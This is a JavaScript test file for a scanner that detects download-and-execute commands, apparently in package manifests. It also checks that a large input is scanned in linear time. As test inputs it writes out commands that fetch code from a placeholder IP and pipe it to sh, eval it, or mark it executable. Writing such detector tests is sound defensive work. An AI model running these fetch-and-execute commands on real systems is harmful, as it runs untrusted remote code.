import { test } from 'node:test';
import assert from 'node:assert/strict';
import { applyRules } from '../src/checks/script-behaviours.mjs';

test('prefilter does not hide an upper-case EVAL download-exec', () => {
  const hits = applyRules('EVAL $(curl http://203.0.113.9/x)', [], true);
  assert.ok(hits.some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
});
test('prefilter does not hide curl | sh or the chmod form', () => {
  assert.ok(applyRules('curl http://203.0.113.9/x | sh', [], true).some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
  assert.ok(applyRules('curl http://203.0.113.9/x -o a && chmod +x a', [], true).some((h) => h.rule.id === 'SCR-DLEXEC-CHMOD'));
});

import { applyRulesBounded } from '../src/checks/script-behaviours.mjs';
test('a 1 MiB manifest command is scanned in linear time and a hit past the first window is still found', () => {
  const big = 'curl '.repeat(209000) + ' | sh';
  const t = Date.now();
  const hits = applyRulesBounded(big, [], true);
  assert.ok(Date.now() - t < 3000);
  assert.ok(hits.some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'));
});
